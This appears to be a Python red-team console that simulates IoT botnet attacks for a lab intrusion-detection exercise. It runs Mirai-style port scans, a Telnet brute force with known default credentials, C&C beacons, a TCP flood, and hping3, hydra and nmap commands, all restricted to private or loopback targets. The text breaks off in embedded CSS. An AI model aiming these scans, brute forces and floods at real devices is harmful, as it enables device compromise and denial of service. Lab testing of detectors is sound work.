# -*- coding: utf-8 -*-
"""
RED TEAM — STRICT BLACK-BOX IoT BOTNET ATTACK CONSOLE (MÁY 2 - 100% STANDALONE)
Hoàn toàn độc lập bằng Python 3 Standard Library:
- Không import bất kỳ module nào của Blue Team hay ML engine.
- Chỉ biết Target IP của thiết bị IoT (ví dụ Máy 1) và chỉ tương tác qua TCP/HTTP thật.
- Chỉ quan sát tín hiệu Black-Box tầng mạng (HTTP status code, TCP RST / ACK, RTT ms, bytes).
"""

import argparse
import hmac
import ipaddress
import json
import os
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

MAX_BODY_BYTES = 1_048_576
DEFAULT_TARGET_IP = ""
DEFAULT_HTTP_PORT = 8088
DEFAULT_TELNET_PORT = 2323
DEFAULT_FLOOD_PORT = 8080
DEFAULT_CONSOLE_PORT = 9091

_history_lock = threading.Lock()
_probe_history = []


_RADMIN_VPN_NET = ipaddress.ip_network("26.0.0.0/8")


def validate_target_ip(raw_ip: str) -> str:
    """Chỉ cho phép mục tiêu là localhost hoặc IP private/loopback hợp lệ trong phòng Lab."""
    text = (raw_ip or "").strip()
    if not text:
        raise ValueError("Target IP must not be empty")
    if text.lower() == "localhost":
        return "127.0.0.1"
    try:
        ip_obj = ipaddress.ip_address(text)
    except ValueError as exc:
        raise ValueError(f"Only IP literals or 'localhost' are permitted (got {raw_ip!r})") from exc

    ip = getattr(ip_obj, "ipv4_mapped", None) or ip_obj
    allow_radmin = os.environ.get("RED_ALLOW_RADMIN_VPN", "").strip().lower() in ("1", "true", "yes")
    in_allowed_vpn = allow_radmin and isinstance(ip, ipaddress.IPv4Address) and ip in _RADMIN_VPN_NET
    if (
        ip.is_unspecified
        or ip.is_reserved
        or ip.is_multicast
        or ip.is_link_local
        or not (ip.is_loopback or ip.is_private or in_allowed_vpn)
    ):
        raise ValueError(f"Disallowed target IP address outside private lab/loopback: {raw_ip}")
    return str(ip_obj)


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        raise urllib.error.HTTPError(
            req.full_url,
            code,
            f"HTTP redirect disabled ({newurl})",
            headers,
            fp,
        )


def _record_probes(entries) -> None:
    with _history_lock:
        for item in entries:
            _probe_history.insert(0, item)
        del _probe_history[120:]


def _make_record(
    scenario: str,
    target: str,
    proto: str,
    bytes_sent: int,
    bytes_recv: int,
    rtt_ms: float,
    outcome: str,
    status_code,
    detail: str,
) -> dict:
    return {
        "time": datetime.now().strftime("%H:%M:%S"),
        "scenario": scenario,
        "target": target,
        "proto": proto,
        "bytes_sent": int(bytes_sent),
        "bytes_recv": int(bytes_recv),
        "rtt_ms": round(float(rtt_ms), 2),
        "outcome": outcome,
        "status_code": status_code,
        "detail": detail,
    }


def _parse_port(val) -> int:
    if val is None or isinstance(val, bool):
        raise ValueError("Invalid port: must be an integer in 1..65535")
    if isinstance(val, str):
        text = val.strip()
        if not text or not text.isdigit():
            raise ValueError("Invalid port: must be an integer in 1..65535")
        port = int(text)
    elif isinstance(val, int):
        port = val
    else:
        raise ValueError("Invalid port: must be an integer in 1..65535")
    if not (1 <= port <= 65535):
        raise ValueError(f"Port out of range (1..65535): {port}")
    return port


def _http_probe(target_ip: str, port: int, path: str, method: str, scenario: str) -> dict:
    host = f"[{target_ip}]" if ":" in target_ip else target_ip
    url = f"http://{host}:{int(port)}{path}"
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirectHandler())
    payload = b"{}" if method == "POST" else None
    headers = {"User-Agent": "SmartHome-App/2.1"}
    if method == "POST":
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=payload, headers=headers, method=method)
    sent_est = len(f"{method} {path} HTTP/1.1\r\n".encode("ascii")) + (len(payload) if payload else 0)
    t0 = time.perf_counter()
    try:
        with opener.open(req, timeout=2.5) as resp:
            body = resp.read()
            rtt = (time.perf_counter() - t0) * 1000.0
            code = int(getattr(resp, "status", 200))
            return _make_record(
                scenario=scenario,
                target=f"{host}:{port}{path}",
                proto=f"HTTP {method}",
                bytes_sent=sent_est,
                bytes_recv=len(body),
                rtt_ms=rtt,
                outcome="ALLOWED",
                status_code=code,
                detail=f"HTTP {code} OK ({len(body)} bytes)",
            )
    except urllib.error.HTTPError as exc:
        body = exc.read() if hasattr(exc, "read") else b""
        rtt = (time.perf_counter() - t0) * 1000.0
        code = int(exc.code)
        if code == 403:
            outcome = "BLOCKED (HTTP 403)"
        elif code == 503:
            outcome = "UNAVAILABLE (HTTP 503)"
        else:
            outcome = f"HTTP_{code}"
        return _make_record(
            scenario=scenario,
            target=f"{host}:{port}{path}",
            proto=f"HTTP {method}",
            bytes_sent=sent_est,
            bytes_recv=len(body),
            rtt_ms=rtt,
            outcome=outcome,
            status_code=code,
            detail=body.decode("utf-8", errors="replace").strip()[:120] or f"HTTP {code}",
        )
    except (ConnectionResetError, urllib.error.URLError, OSError) as exc:
        rtt = (time.perf_counter() - t0) * 1000.0
        reason = getattr(exc, "reason", exc)
        is_reset = isinstance(reason, ConnectionResetError) or "reset" in str(reason).lower()
        return _make_record(
            scenario=scenario,
            target=f"{host}:{port}{path}",
            proto=f"HTTP {method}",
            bytes_sent=sent_est,
            bytes_recv=0,
            rtt_ms=rtt,
            outcome="BLOCKED (TCP RST)" if is_reset else "ERROR",
            status_code=None,
            detail=str(reason)[:120],
        )


def run_benign_user(target_ip: str, http_port: int = DEFAULT_HTTP_PORT) -> list:
    ip = validate_target_ip(target_ip)
    results = [
        _http_probe(ip, http_port, "/", "GET", "benign_user"),
        _http_probe(ip, http_port, "/api/user_action?act=sync_ntp", "POST", "benign_user"),
    ]
    _record_probes(results)
    return results


def _tcp_port_scan(target_ip: str, ports, scenario: str) -> list:
    ip = validate_target_ip(target_ip)
    results = []
    for p in ports:
        port = int(p)
        t0 = time.perf_counter()
        outcome = "CLOSED"
        detail = "Connection refused"
        bytes_recv = 0
        sock = None
        try:
            sock = socket.create_connection((ip, port), timeout=0.6)
            sock.settimeout(0.35)
            try:
                data = sock.recv(64)
                bytes_recv = len(data)
                outcome = "OPEN"
                if bytes_recv > 0:
                    detail = f"Banner ({bytes_recv}B): {data.decode('utf-8', errors='replace').strip()[:48]}"
                else:
                    detail = "TCP connected (clean close)"
            except ConnectionResetError:
                outcome = "BLOCKED (TCP RST)"
                detail = "Peer reset connection (TCP RST)"
            except (socket.timeout, TimeoutError):
                outcome = "OPEN"
                detail = "TCP handshake accepted (silent service)"
        except ConnectionResetError:
            outcome = "BLOCKED (TCP RST)"
            detail = "Reset during handshake"
        except ConnectionRefusedError:
            outcome = "CLOSED"
            detail = "TCP connection refused"
        except (socket.timeout, TimeoutError):
            outcome = "FILTERED/TIMEOUT"
            detail = "TCP SYN timed out"
        except OSError as exc:
            outcome = "ERROR"
            detail = str(exc)[:100]
        finally:
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass

        rtt = (time.perf_counter() - t0) * 1000.0
        results.append(
            _make_record(
                scenario=scenario,
                target=f"{ip}:{port}",
                proto="TCP SYN",
                bytes_sent=0,
                bytes_recv=bytes_recv,
                rtt_ms=rtt,
                outcome=outcome,
                status_code=None,
                detail=detail,
            )
        )
        time.sleep(0.05)

    _record_probes(results)
    return results


def run_mirai_port_scan(
    target_ip: str,
    ports=(2323, 2222, 5555, 7547, 8080, 37215, 8088),
) -> list:
    return _tcp_port_scan(target_ip, ports=ports, scenario="mirai_port_scan")


def run_okiru_scan(
    target_ip: str,
    ports=(2323, 37215, 52869, 8080, 8088),
) -> list:
    """Black-box TCP scan simulating Okiru botnet targeting Telnet and IoT router ports (incl. Realtek 52869)."""
    return _tcp_port_scan(target_ip, ports=ports, scenario="okiru_scan")


def run_mirai_telnet_bruteforce(
    target_ip: str,
    telnet_port: int = DEFAULT_TELNET_PORT,
) -> list:
    ip = validate_target_ip(target_ip)
    port = int(telnet_port)
    creds = [
        ("root", "vizxv"),
        ("admin", "admin"),
        ("root", "xc3511"),
        ("support", "support"),
        ("user", "user"),
        ("root", "123456"),
    ]
    results = []
    for user, pwd in creds:
        t0 = time.perf_counter()
        sent = 0
        recvd = 0
        outcome = "ERROR"
        detail = ""
        sock = None
        try:
            sock = socket.create_connection((ip, port), timeout=0.6)
            sock.settimeout(0.5)
            banner = sock.recv(256)
            recvd += len(banner)
            if not banner:
                # Empty recv = clean FIN close, not a RST (ponytail round-2 #4).
                outcome = "CLOSED (clean close)"
                detail = "Session closed cleanly before login banner (FIN)"
            else:
                u_bytes = f"{user}\r\n".encode("ascii")
                sock.sendall(u_bytes)
                sent += len(u_bytes)
                pw_prompt = sock.recv(256)
                recvd += len(pw_prompt)
                p_bytes = f"{pwd}\r\n".encode("ascii")
                sock.sendall(p_bytes)
                sent += len(p_bytes)
                resp = sock.recv(256)
                recvd += len(resp)
                resp_txt = resp.decode("utf-8", errors="replace").strip()
                if "Login incorrect" in resp_txt:
                    outcome = "AUTH_FAILED (OPEN)"
                    detail = f"{user}:{pwd} -> Login incorrect"
                elif not resp:
                    # Empty recv = clean FIN close, not a RST (ponytail round-2 #4).
                    outcome = "CLOSED (clean close)"
                    detail = f"{user}:{pwd} -> Session closed cleanly without auth reply (FIN)"
                else:
                    outcome = "OPEN"
                    detail = f"{user}:{pwd} -> {resp_txt[:60]}"
        except (ConnectionResetError, BrokenPipeError):
            outcome = "BLOCKED (TCP RST)"
            detail = f"{user}:{pwd} -> TCP RST received"
        except ConnectionRefusedError:
            outcome = "CLOSED"
            detail = "Telnet port refused"
        except (socket.timeout, TimeoutError):
            outcome = "FILTERED/TIMEOUT"
            detail = f"{user}:{pwd} -> Timeout"
        except OSError as exc:
            outcome = "ERROR"
            detail = str(exc)[:100]
        finally:
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass

        rtt = (time.perf_counter() - t0) * 1000.0
        results.append(
            _make_record(
                scenario="mirai_bruteforce",
                target=f"{ip}:{port}",
                proto="TCP Telnet",
                bytes_sent=sent,
                bytes_recv=recvd,
                rtt_ms=rtt,
                outcome=outcome,
                status_code=None,
                detail=detail,
            )
        )
        time.sleep(0.06)

    _record_probes(results)
    return results


def run_torii_cnc_beacon(
    target_ip: str,
    ports=(4444, 6667, 4444, 8443),
) -> list:
    ip = validate_target_ip(target_ip)
    beacon_msg = b"BEACON|id=iot-cam01|arch=arm64\n"
    results = []
    for p in ports:
        port = int(p)
        t0 = time.perf_counter()
        sent = 0
        recvd = 0
        outcome = "ERROR"
        detail = ""
        sock = None
        try:
            sock = socket.create_connection((ip, port), timeout=0.8)
            sock.settimeout(1.0)
            sock.sendall(beacon_msg)
            sent = len(beacon_msg)
            reply = sock.recv(64)
            recvd = len(reply)
            if reply.strip() == b"ACK":
                outcome = "CONNECTED (ACK)"
                detail = f"C&C channel active ({reply.decode('utf-8', errors='replace').strip()})"
            elif not reply:
                # Empty recv = clean FIN close, not a RST (ponytail round-2 #4).
                outcome = "CLOSED (clean close)"
                detail = "Session closed cleanly without ACK (FIN)"
            else:
                outcome = "OPEN"
                detail = f"Reply ({recvd}B)"
        except (ConnectionResetError, BrokenPipeError):
            outcome = "BLOCKED (TCP RST)"
            detail = "C&C channel reset (TCP RST)"
        except ConnectionRefusedError:
            outcome = "CLOSED"
            detail = "Port closed/refused"
        except (socket.timeout, TimeoutError):
            outcome = "FILTERED/TIMEOUT"
            detail = "No C&C response (timeout)"
        except OSError as exc:
            outcome = "ERROR"
            detail = str(exc)[:100]
        finally:
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass

        rtt = (time.perf_counter() - t0) * 1000.0
        results.append(
            _make_record(
                scenario="torii_cnc",
                target=f"{ip}:{port}",
                proto="TCP C&C",
                bytes_sent=sent,
                bytes_recv=recvd,
                rtt_ms=rtt,
                outcome=outcome,
                status_code=None,
                detail=detail,
            )
        )
        time.sleep(0.06)

    _record_probes(results)
    return results


def run_hajime_tcp_flood(
    target_ip: str,
    flood_port: int = DEFAULT_FLOOD_PORT,
    count: int = 10,
) -> list:
    ip = validate_target_ip(target_ip)
    port = int(flood_port)
    burst = b"A" * 16384
    results = []
    for idx in range(int(count)):
        t0 = time.perf_counter()
        sent = 0
        recvd = 0
        outcome = "SENT (OPEN)"
        detail = ""
        sock = None
        try:
            sock = socket.create_connection((ip, port), timeout=0.5)
            sock.settimeout(0.35)
            sock.sendall(burst)
            sent = len(burst)
            try:
                resp = sock.recv(32)
                recvd = len(resp)
                outcome = "SENT (OPEN)"
                detail = f"Burst #{idx + 1}: {sent}B accepted"
            except ConnectionResetError:
                outcome = "BLOCKED (TCP RST)"
                detail = f"Burst #{idx + 1}: Connection reset (TCP RST)"
            except (socket.timeout, TimeoutError):
                outcome = "SENT (OPEN)"
                detail = f"Burst #{idx + 1}: {sent}B flushed"
        except (ConnectionResetError, BrokenPipeError):
            outcome = "BLOCKED (TCP RST)"
            detail = f"Burst #{idx + 1}: Rejected via TCP RST"
        except ConnectionRefusedError:
            outcome = "CLOSED"
            detail = "Target flood port closed"
        except (socket.timeout, TimeoutError):
            outcome = "FILTERED/TIMEOUT"
            detail = f"Burst #{idx + 1}: Timed out"
        except OSError as exc:
            outcome = "ERROR"
            detail = str(exc)[:100]
        finally:
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass

        rtt = (time.perf_counter() - t0) * 1000.0
        results.append(
            _make_record(
                scenario="hajime_flood",
                target=f"{ip}:{port}",
                proto="TCP Flood",
                bytes_sent=sent,
                bytes_recv=recvd,
                rtt_ms=rtt,
                outcome=outcome,
                status_code=None,
                detail=detail,
            )
        )
        time.sleep(0.03)

    _record_probes(results)
    return results


def run_verify_isolation(target_ip: str, soc_port: int = 5000) -> list:
    ip = validate_target_ip(target_ip)
    port = int(soc_port)
    # A loopback target shares the host with the SOC by definition: a
    # successful connect only proves the SOC is reachable on this laptop,
    # not that it is exposed on the LAN (ponytail round-2 #3). Judge LAN
    # exposure from a peer laptop instead.
    try:
        ip_obj = ipaddress.ip_address(ip)
        mapped = getattr(ip_obj, "ipv4_mapped", None)
        is_loopback = (mapped or ip_obj).is_loopback
    except ValueError:
        is_loopback = False
    t0 = time.perf_counter()
    sock = None
    try:
        sock = socket.create_connection((ip, port), timeout=0.5)
        if is_loopback:
            outcome = "SAME-HOST (LOOPBACK)"
            detail = (
                f"Port {port} accepted TCP connection on loopback — the SOC "
                "is loopback-only by design; judge LAN exposure from a peer laptop."
            )
        else:
            outcome = "EXPOSED (OPEN)"
            detail = f"Port {port} accepted TCP connection — internal SOC must stay loopback-only!"
    except (ConnectionRefusedError, TimeoutError, socket.timeout, OSError) as exc:
        outcome = "ISOLATED (CLOSED/REFUSED)"
        detail = f"Port {port} unreachable from Red Team ({type(exc).__name__})"
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass

    rtt = (time.perf_counter() - t0) * 1000.0
    res = [
        _make_record(
            scenario="verify_isolation",
            target=f"{ip}:{port}",
            proto="TCP Probe",
            bytes_sent=0,
            bytes_recv=0,
            rtt_ms=rtt,
            outcome=outcome,
            status_code=None,
            detail=detail,
        )
    ]
    _record_probes(res)
    return res


CLI_SCENARIOS = {
    "cli_curl": ("Benign HTTP (curl)", "curl"),
    "cli_nmap_connect": ("Nmap TCP Connect (-sT)", "nmap"),
    "cli_nmap_syn": ("Nmap SYN Scan (-sS)", "nmap"),
    "cli_hping3": ("SYN Flood (hping3)", "hping3"),
    "cli_hydra_telnet": ("Telnet Brute-Force (hydra)", "hydra"),
    "cli_nc_cnc": ("C&C Beacon (nc)", "nc"),
}


def _cli_steps(scenario: str, ip: str, http_port: int, telnet_port: int):
    hp = _parse_port(http_port)
    tp = _parse_port(telnet_port)
    if scenario == "cli_curl":
        return [(["curl", "-sS", "-i", "--max-time", "3", f"http://{ip}:{hp}/"], None)]
    if scenario == "cli_nmap_connect":
        return [(["nmap", "-sT", "-Pn", "-n", "--max-retries", "1", "-p", "22,23,80,443,1883,2323,4444,6667,8088,8443", ip], None)]
    if scenario == "cli_nmap_syn":
        return [(["nmap", "-sS", "-Pn", "-n", "--max-retries", "1", "-p", "22,23,80,443,1883,2323,4444,6667,8088,8443", ip], None)]
    if scenario == "cli_hping3":
        return [(["hping3", "-S", "-p", "80", "-c", "40", "-i", "u20000", ip], None)]
    if scenario == "cli_hydra_telnet":
        pass_file = "/lab/mini_pass.txt"
        return [(["hydra", "-t", "2", "-w", "3", "-l", "root", "-P", pass_file, "-s", str(tp), "-V", ip, "telnet"], None)]
    if scenario == "cli_nc_cnc":
        return [
            (["nc", "-w", "2", ip, "4444"], "PING bot_01\n"),
            (["nc", "-w", "2", ip, "6667"], "NICK bot01\r\nUSER bot 0 * :bot\r\n"),
            (["nc", "-w", "2", ip, "8443"], "BEACON status=ready\n"),
        ]
    raise ValueError(f"Unknown CLI scenario: {scenario!r}")


def _resolve_cli_argv(argv: list, binary_name: str, target_ip: str = ""):
    """Run inside iot-real-red for isolated 172.31.99.x targets or non-native tools; else run native."""
    in_docker_lab = str(target_ip).startswith("172.31.99.")
    if not in_docker_lab and binary_name != "hydra" and shutil.which(binary_name):
        return list(argv), "native"
    if shutil.which("docker"):
        chk = subprocess.run(
            ["docker", "inspect", "-f", "{{.State.Running}}", "iot-real-red"],
            shell=False, capture_output=True, text=True, timeout=3,
        )
        if chk.returncode == 0 and chk.stdout.strip() == "true":
            return ["docker", "exec", "-i", "iot-real-red"] + list(argv), "docker:iot-real-red"
    if not in_docker_lab and binary_name != "hydra" and shutil.which(binary_name):
        return list(argv), "native"
    return None, "missing"


def run_cli_tool(
    scenario: str,
    target_ip: str,
    http_port: int = DEFAULT_HTTP_PORT,
    telnet_port: int = DEFAULT_TELNET_PORT,
) -> tuple:
    """Execute an allowlisted real CLI tool safely (shell=False) and return (records, cli_output)."""
    if scenario not in CLI_SCENARIOS:
        raise ValueError(f"Unknown CLI scenario: {scenario!r}")
    ip = validate_target_ip(target_ip)
    label, binary = CLI_SCENARIOS[scenario]
    steps = _cli_steps(scenario, ip, http_port=http_port, telnet_port=telnet_port)

    t0 = time.perf_counter()
    outputs = []
    mode_used = "missing"
    rc_last = 0
    for argv, stdin_text in steps:
        run_argv, mode = _resolve_cli_argv(argv, binary, target_ip=ip)
        if run_argv is None:
            msg = f"{binary} chưa được cài trên máy và container iot-real-red chưa chạy (chạy .\\real_packet_lab\\start_real_lab.ps1)."
            rec = _make_record(scenario, f"{ip}:{http_port}", f"CLI {binary}", 0, 0, 0.0, "UNAVAILABLE", None, msg)
            _record_probes([rec])
            return [rec], msg
        mode_used = mode
        try:
            proc = subprocess.run(run_argv, input=stdin_text, shell=False, capture_output=True, text=True, timeout=20)
            rc_last = proc.returncode
            body = (proc.stdout or "") + (("\n[stderr]\n" + proc.stderr) if proc.stderr else "")
            outputs.append(f"$ {' '.join(argv)}\n[{mode} | exit={proc.returncode}]\n{body.strip()}")
        except subprocess.TimeoutExpired:
            rc_last = 124
            outputs.append(f"$ {' '.join(argv)}\n[{mode} | exit=124 TIMEOUT (>20s)]")

    rtt = (time.perf_counter() - t0) * 1000.0
    cli_output = "\n\n".join(outputs)
    http_code = None
    if scenario == "cli_curl" and rc_last == 0:
        for ln in cli_output.splitlines():
            s_ln = ln.strip()
            if s_ln.startswith("HTTP/"):
                parts = s_ln.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    http_code = int(parts[1])
    if rc_last in (28, 124):
        outcome = "BLOCKED (TIMEOUT)"
    elif scenario == "cli_curl" and http_code is not None:
        if http_code == 403:
            outcome = "BLOCKED (HTTP 403)"
        elif http_code == 503:
            outcome = "UNAVAILABLE (HTTP 503)"
        elif 200 <= http_code < 400:
            outcome = "ALLOWED"
        else:
            outcome = f"HTTP_{http_code}"
    elif rc_last == 0:
        outcome = "ALLOWED" if scenario == "cli_curl" else "SENT (CLI)"
    else:
        outcome = f"CLI_EXIT_{rc_last}"
    rec = _make_record(
        scenario=scenario,
        target=f"{ip}:{http_port if scenario == 'cli_curl' else (telnet_port if scenario == 'cli_hydra_telnet' else 'multi')}",
        proto=f"CLI {binary}",
        bytes_sent=0,
        bytes_recv=len(cli_output.encode("utf-8", errors="ignore")),
        rtt_ms=rtt,
        outcome=outcome,
        status_code=http_code if http_code is not None else rc_last,
        detail=f"{label} via {mode_used} ({'HTTP ' + str(http_code) if http_code is not None else 'exit=' + str(rc_last)})",
    )
    _record_probes([rec])
    return [rec], cli_output


def run_scenario(
    scenario: str,
    target_ip: str,
    http_port: int = DEFAULT_HTTP_PORT,
    telnet_port: int = DEFAULT_TELNET_PORT,
    flood_port: int = DEFAULT_FLOOD_PORT,
) -> list:
    if scenario == "benign_user":
        return run_benign_user(target_ip, http_port=http_port)
    if scenario == "mirai_port_scan":
        return run_mirai_port_scan(target_ip)
    if scenario == "mirai_bruteforce":
        return run_mirai_telnet_bruteforce(target_ip, telnet_port=telnet_port)
    if scenario == "torii_cnc":
        return run_torii_cnc_beacon(target_ip)
    if scenario == "hajime_flood":
        return run_hajime_tcp_flood(target_ip, flood_port=flood_port)
    if scenario == "okiru_scan":
        return run_okiru_scan(target_ip)
    if scenario == "verify_isolation":
        return run_verify_isolation(target_ip, soc_port=5000)
    if scenario in CLI_SCENARIOS:
        recs, _ = run_cli_tool(scenario, target_ip, http_port=http_port, telnet_port=telnet_port)
        return recs
    raise ValueError(f"Unknown campaign scenario: {scenario!r}")


class _BoundedThreadingHTTPServer(ThreadingHTTPServer):
    """ThreadingHTTPServer with a hard cap on concurrent request threads
    (ponytail round-2 #5). When the cap (64) is hit, the connection is
    closed immediately instead of spawning another thread, so a flood of
    slow connections cannot exhaust threads/memory."""
    _request_semaphore = threading.BoundedSemaphore(64)

    def process_request(self, request, client_address):
        if not self._request_semaphore.acquire(blocking=False):
            try:
                request.close()
            except Exception:
                pass
            return
        try:
            super().process_request(request, client_address)
        except Exception:
            self._request_semaphore.release()
            raise

    def process_request_thread(self, request, client_address):
        try:
            super().process_request_thread(request, client_address)
        finally:
            self._request_semaphore.release()


def _build_handler(default_target_ip: str, http_port: int, telnet_port: int, flood_port: int):
    class RedTeamBlackBoxHandler(BaseHTTPRequestHandler):
        # Socket timeout per connection (ponytail round-2 #5).
        timeout = 10

        def log_message(self, format, *args):
            pass

        def _send_json(self, data, status: int = 200):
            raw = json.dumps(data, ensure_ascii=False).encode("utf-8")
            self.send_response(status)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def do_GET(self):
            if self.path == "/api/history":
                with _history_lock:
                    snap = list(_probe_history)
                self._send_json(snap)
                return

            html = f"""<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Red Team · Black-Box Probe Console</title>
    <style>
        :root {{
            --bg: #0b0b0c;
            --surface: #121214;
            --surface-2: #18181b;
            --border: #252529;
            --border-strong: #34343b;
            --text: #f4f4f5;
            --muted: #9a9aa3;
            --dim: #71717a;
            --red: #ef4444;
            --red-soft: rgba(239, 68, 68, 0.11);
            --green: #10b981;
            --green-soft: rgba(16, 185, 129, 0.11);
            --sans: 'Inter', 'SF Pro Text', 'Segoe UI', system-ui, -apple-system, sans-serif;
            --mono: 'JetBrains Mono', 'Cascadia Mono', 'Consolas', ui-monospace, monospace;
        }}
        * {{ box-sizing: border-box; }}
        html, body {{ margin: 0; padding: 0; }}
        body {{
            font-family: var(--sans);
            background-color: var(--bg);
            background-image: linear-gradient(to right, rgba(255,255,255,0.025) 1px, transparent 1px),
                              linear-gradient(to bottom, rgba(255,255,255,0.025) 1px, transparent 1px);
            background-size: 32px 32px;
            color: var(--text);
            padding: 20px 22px 30px;
            font-size: 13px;
            line-height: 1.45;
            -webkit-font-smoothing: antialiased;
        }}
        .container {{ max-width: 1140px; margin: 0 auto; }}
        .header {{
            background: var(--surface);
            border: 1px solid var(--border);
            border-top: 2px solid var(--red);
            border-radius: 8px;
            padding: 15px 20px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            gap: 14px;
            flex-wrap: wrap;
        }}
        .brand {{ display: flex; align-items: center; gap: 12px; }}
        .mark {{
            width: 34px;
            height: 34px;
            border-radius: 7px;
            background: var(--red-soft);
            border: 1px solid rgba(239, 68, 68, 0.35);
            color: #f87171;
            display: grid;
            place-items: center;
            flex-shrink: 0;
        }}
        .header h1 {{
            margin: 0;
            font-size: 15.5px;
            font-weight: 600;
            letter-spacing: -0.015em;
        }}
        .header p {{ margin: 2px 0 0 0; font-size: 12px; color: var(--muted); }}
        .badge {{
            font-family: var(--mono);
            font-size: 10.5px;
            font-weight: 600;
            letter-spacing: 0.05em;
            color: #fca5a5;
            background: var(--red-soft);
            border: 1px solid rgba(239, 68, 68, 0.35);
            padding: 4px 9px;
            border-radius: 4px;
        }}
        .kpi-strip {{
            display: grid;
            grid-template-columns: repeat(4, minmax(0, 1fr));
            background: var(--surface);
            border: 1px solid var(--border);
            border-radius: 8px;
            overflow: hidden;
            margin-top: 14px;
        }}
        .kpi {{
            padding: 13px 16px;
            border-right: 1px solid var(--border);
        }}
        .kpi:last-child {{ border-right: none; }}
        .kpi-label {{
            font-size: 10.5px;
            color: var(--dim);
            text-transform: uppercase;
            letter-spacing: 0.06em;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 6px;
        }}
        .dot {{ width: 6px; height: 6px; border-radius: 50%; }}
        .kpi-val {{
            font-family: var(--mono);
            font-variant-numeric: tabular-nums;
            font-size: 22px;
            font-weight: 600;
            margin-top: 5px;
            color: var(--text);
        }}
        .target-bar {{
            background: var(--surface);
            border: 1px solid var(--border);
            border-radius: 8px;
            padding: 12px 16px;
            margin-top: 14px;
            display: grid;
            grid-template-columns: 1.4fr 0.6fr 0.6fr 0.6fr 1.2fr;
            gap: 10px;
        }}
        .field label {{
            display: block;
            font-size: 10.5px;
            color: var(--dim);
            text-transform: uppercase;
            letter-spacing: 0.05em;
            font-weight: 600;
            margin-bottom: 4px;
        }}
        input {{
            width: 100%;
            height: 32px;
            background: var(--bg);
            border: 1px solid var(--border-strong);
            color: var(--text);
            padding: 0 10px;
            border-radius: 5px;
            font-family: var(--mono);
            font-size: 12px;
            outline: none;
            transition: border-color 0.15s;
        }}
        input:focus {{ border-color: var(--red); }}
        .notice {{
            display: none;
            margin-top: 12px;
            padding: 9px 12px;
            border-radius: 6px;
            border: 1px solid rgba(239, 68, 68, 0.4);
            background: var(--red-soft);
            color: #fca5a5;
            font-size: 12px;
            font-family: var(--mono);
        }}
        .grid {{
            display: grid;
            grid-template-columns: repeat(3, minmax(0, 1fr));
            gap: 12px;
            margin-top: 14px;
        }}
        .card {{
            background: var(--surface);
            border: 1px solid var(--border);
            border-radius: 8px;
            padding: 14px 16px;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            gap: 12px;
            transition: border-color 0.15s;
        }}
        .card:hover {{ border-color: var(--border-strong); }}
        .card-head {{
            display: flex;
            justify-content: space-between;
            align-items: center;
            gap: 8px;
            margin-bottom: 6px;
        }}
        .card h3 {{ margin: 0; font-size: 13.5px; font-weight: 600; color: var(--text); }}
        .tag {{
            font-family: var(--mono);
            font-size: 10px;
            color: var(--muted);
            background: var(--surface-2);
            border: 1px solid var(--border);
            padding: 1px 6px;
            border-radius: 4px;
            white-space: nowrap;
        }}
        .card p {{ margin: 0; font-size: 12px; color: var(--muted); line-height: 1.5; }}
        .btn {{
            width: 100%;
            height: 32px;
            border-radius: 5px;
            border: 1px solid var(--border-strong);
            background: var(--surface-2);
            color: var(--text);
            font-family: var(--sans);
            font-weight: 500;
            font-size: 12px;
            cursor: pointer;
            transition: background 0.15s, border-color 0.15s;
        }}
        .btn:hover {{ background: #232329; }}
        .btn:disabled {{ opacity: 0.5; cursor: wait; }}
        .btn-atk {{
            background: #b91c1c;
            border-color: #ef4444;
            color: #fff;
            font-weight: 600;
        }}
        .btn-atk:hover {{ background: #dc2626; }}
        .btn-ben {{
            background: var(--green-soft);
            border-color: rgba(16, 185, 129, 0.4);
            color: #6ee7b7;
        }}
        .btn-ben:hover {{ background: rgba(16, 185, 129, 0.2); }}
        .log-panel {{
            background: var(--surface);
            border: 1px solid var(--border);
            border-radius: 8px;
            overflow: hidden;
            margin-top: 14px;
        }}
        .log-head {{
            padding: 10px 16px;
            border-bottom: 1px solid var(--border);
            display: flex;
            justify-content: space-between;
            align-items: center;
        }}
        .log-head h2 {{ margin: 0; font-size: 12.5px; font-weight: 600; }}
        .table-wrap {{ overflow-x: auto; max-height: 380px; overflow-y: auto; }}
        table {{ width: 100%; border-collapse: collapse; font-size: 12px; }}
        th {{
            position: sticky;
            top: 0;
            text-align: left;
            padding: 8px 10px;
            background: var(--surface-2);
            color: var(--dim);
            font-size: 10.5px;
            text-transform: uppercase;
            letter-spacing: 0.05em;
            border-bottom: 1px solid var(--border);
            white-space: nowrap;
        }}
        td {{
            padding: 7px 10px;
            border-bottom: 1px solid #1b1b20;
            font-family: var(--mono);
            font-size: 11.5px;
            font-variant-numeric: tabular-nums;
            vertical-align: middle;
        }}
        .row-blk td:first-child {{ box-shadow: inset 2px 0 0 var(--red); }}
        .row-ok td:first-child {{ box-shadow: inset 2px 0 0 var(--green); }}
        .pill {{
            display: inline-block;
            padding: 2px 7px;
            border-radius: 4px;
            font-size: 10.5px;
            font-weight: 600;
            white-space: nowrap;
        }}
        .pill-blk {{ background: var(--red-soft); color: #fca5a5; border: 1px solid rgba(239, 68, 68, 0.35); }}
        .pill-ok {{ background: var(--green-soft); color: #6ee7b7; border: 1px solid rgba(16, 185, 129, 0.35); }}
